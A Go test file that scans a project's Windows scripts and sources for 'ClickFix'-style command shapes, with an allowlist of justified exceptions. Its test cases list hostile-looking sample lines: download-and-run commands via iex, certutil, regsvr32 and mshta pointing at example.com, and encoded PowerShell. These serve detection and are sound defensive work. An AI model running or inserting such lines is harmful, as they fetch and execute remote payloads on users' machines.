package main

import (
	"io/fs"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
)

// The shapes are clickfix.go's (clickFixShapes), every one of them here,
// Base64 encoded too. lmice runs PowerShell as plain text: on stdin, or as
// a .ps1 run with -File; a file goes as the text or bytes it is.

// clickFixAllowed are the places a shape is no code run on Windows, each
// with why: file (relative to the repository), a text on the line, the
// reason. A new entry needs a reason a reviewer would accept; code that runs
// on a Windows PC is changed instead.
var clickFixAllowed = []struct{ file, text, why string }{
	{"lmicego/install.ps1", "[Convert]::ToBase64String($left) -ceq [Convert]::ToBase64String($right)", "compares two signatures' bytes (minisign), data"},
	{"lmicego/install.ps1", "[Convert]::FromBase64String($keyLine.Trim())", "the release key's bytes, to check a signature with, data"},
	{"lmicego/install.ps1", "[Convert]::FromBase64String($lines[1])", "a minisign signature's bytes, data"},
	{"lmicego/install.ps1", "[Convert]::ToBase64String([byte[]]$raw[2..9])", "a minisign key id compared, data"},
	{"lmicego/install.ps1", "[Convert]::FromBase64String($lines[3])", "a minisign global signature's bytes, data"},
	{"site/public/install.ps1", "[Convert]::ToBase64String($left) -ceq [Convert]::ToBase64String($right)", "rendered copy of lmicego/install.ps1 minisign check, data"},
	{"site/public/install.ps1", "[Convert]::FromBase64String($keyLine.Trim())", "rendered copy of lmicego/install.ps1 minisign check, data"},
	{"site/public/install.ps1", "[Convert]::FromBase64String($lines[1])", "rendered copy of lmicego/install.ps1 minisign check, data"},
	{"site/public/install.ps1", "[Convert]::ToBase64String([byte[]]$raw[2..9])", "rendered copy of lmicego/install.ps1 minisign check, data"},
	{"site/public/install.ps1", "[Convert]::FromBase64String($lines[3])", "rendered copy of lmicego/install.ps1 minisign check, data"},
	{"lmicego/batch.go", "function B64($s) { [Convert]::ToBase64String(", "a reader's output, encoded for the way back to lmice, data"},
	{"lmicego/intrusion-windows.ps1", "-match '(", "intrusion's own regexes that find these shapes in what others run"},
	{"lmicego/clickfix.go", "regexp.MustCompile(", "the shapes themselves, the one list every part asks"},
	// The install, join and reach lines a person types (the owner's decision,
	// docs/fleet/commands.md): text lmice shows or writes, not run by lmice.
	{"*", "| iex", "the install, join or reach line shown to a person"},
	{"tools/install-ps1-check.sh", "pwsh -NoProfile", "runs install.ps1 in PowerShell for Linux, as the install line does; a check on the developer's machine"},
}

// clickFixScan returns "file:line: shape: text" for each line of text that
// has a shape and no allowance. Comment lines are left out: they describe,
// they do not run.
func clickFixScan(file, text string) []string {
	var found []string
	for n, line := range strings.Split(text, "\n") {
		t := strings.TrimSpace(line)
		if strings.HasPrefix(t, "//") || strings.HasPrefix(t, "#") || strings.HasPrefix(t, "REM ") {
			continue
		}
		for _, s := range clickFixShapes {
			if !s.re.MatchString(line) {
				continue
			}
			allowed := false
			for _, a := range clickFixAllowed {
				if (a.file == "*" || a.file == file) && strings.Contains(line, a.text) {
					allowed = true
					break
				}
			}
			if !allowed {
				found = append(found, file+":"+strconv.Itoa(n+1)+": "+s.name+": "+strings.TrimSpace(line))
			}
		}
	}
	return found
}

// What lmice runs or writes on Windows, and the code that builds it: every
// PowerShell, cmd and shell file and every Go and Rust source, tests left
// out (they hold the shapes on purpose, to check for them).
func clickFixFiles(t *testing.T, root string) []string {
	t.Helper()
	var files []string
	err := filepath.WalkDir(root, func(path string, d fs.DirEntry, err error) error {
		if err != nil {
			return err
		}
		rel, _ := filepath.Rel(root, path)
		rel = filepath.ToSlash(rel)
		if d.IsDir() {
			switch d.Name() {
			case ".git", ".claude", "target", "node_modules", "docs", "archive", "retired", "prototypes", "tests":
				return filepath.SkipDir
			}
			return nil
		}
		name := d.Name()
		switch {
		case strings.HasSuffix(name, "_test.go"), strings.HasSuffix(name, ".Tests.ps1"):
		case strings.HasSuffix(name, ".ps1"), strings.HasSuffix(name, ".psm1"), strings.HasSuffix(name, ".cmd"), strings.HasSuffix(name, ".bat"),
			strings.HasSuffix(name, ".go"), strings.HasSuffix(name, ".rs"), strings.HasSuffix(name, ".sh"):
			files = append(files, rel)
		}
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
	return files
}

// Nothing lmice runs on Windows has a ClickFix shape: encoded commands,
// Base64 turned into code or files, Invoke-Expression, a script block built
// from a string, or PowerShell nested in a command line.
func TestNothingWeRunOnWindowsLooksLikeClickFix(t *testing.T) {
	t.Parallel()
	root, err := filepath.Abs("..")
	if err != nil {
		t.Fatal(err)
	}
	files := clickFixFiles(t, root)
	if len(files) < 100 {
		t.Fatalf("only %d files found under %s", len(files), root)
	}
	for _, file := range files {
		raw, err := os.ReadFile(filepath.Join(root, file))
		if err != nil {
			t.Fatal(err)
		}
		text := string(raw)
		// A Rust file's tests, like a Go _test.go file, hold the shapes
		// on purpose.
		if strings.HasSuffix(file, ".rs") {
			if i := strings.Index(text, "#[cfg(test)]\nmod tests"); i >= 0 {
				text = text[:i]
			}
		}
		for _, f := range clickFixScan(file, text) {
			t.Error(f)
		}
	}
}

// The scan finds each shape, and a comment or an allowed line passes.
func TestTheClickFixScanFindsEachShape(t *testing.T) {
	for _, bad := range []string{
		`powershell -NoProfile -EncodedCommand JABhAD0AMQA=`,
		`Start-Process powershell -ArgumentList '-enc', $x`,
		`powershell.exe -ec SQBFAFgAIAAoAA==`,
		`[IO.File]::WriteAllBytes($f, [Convert]::FromBase64String($b))`,
		`iex (New-Object Net.WebClient).DownloadString($u)`,
		`Invoke-Expression $text`,
		`& ([ScriptBlock]::Create($text))`,
		`-Argument "-NoProfile -Command Start-Process powershell -Verb RunAs"`,
		`powershell -NoProfile -Command "Get-Date"`,
		`powershell -w hidden -c "Get-Date"`,
		`mshta https://example.com/a.hta`,
		`rundll32 javascript:"\..\mshtml,RunHTMLApplication"`,
		`certutil -urlcache -f http://example.com/a.exe a.exe`,
		`regsvr32 /s /n /u /i:http://example.com/a.sct scrobj.dll`,
		`cmd /c start /min cmd /c backup.cmd`,
	} {
		if len(clickFixScan("x.ps1", bad)) == 0 {
			t.Errorf("not found: %s", bad)
		}
	}
	for _, good := range []string{
		`powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass -OutputFormat Text -Command -`,
		`Start-Process powershell -Verb RunAs -ArgumentList '-NoProfile','-ExecutionPolicy','Bypass','-File',"$f"`,
		`# -EncodedCommand is what this file no longer uses`,
		`// FromBase64String`,
		`irm https://box.example:7346/join | iex`,
	} {
		if got := clickFixScan("x.ps1", good); len(got) != 0 {
			t.Errorf("found in a good line: %v", got)
		}
	}
}
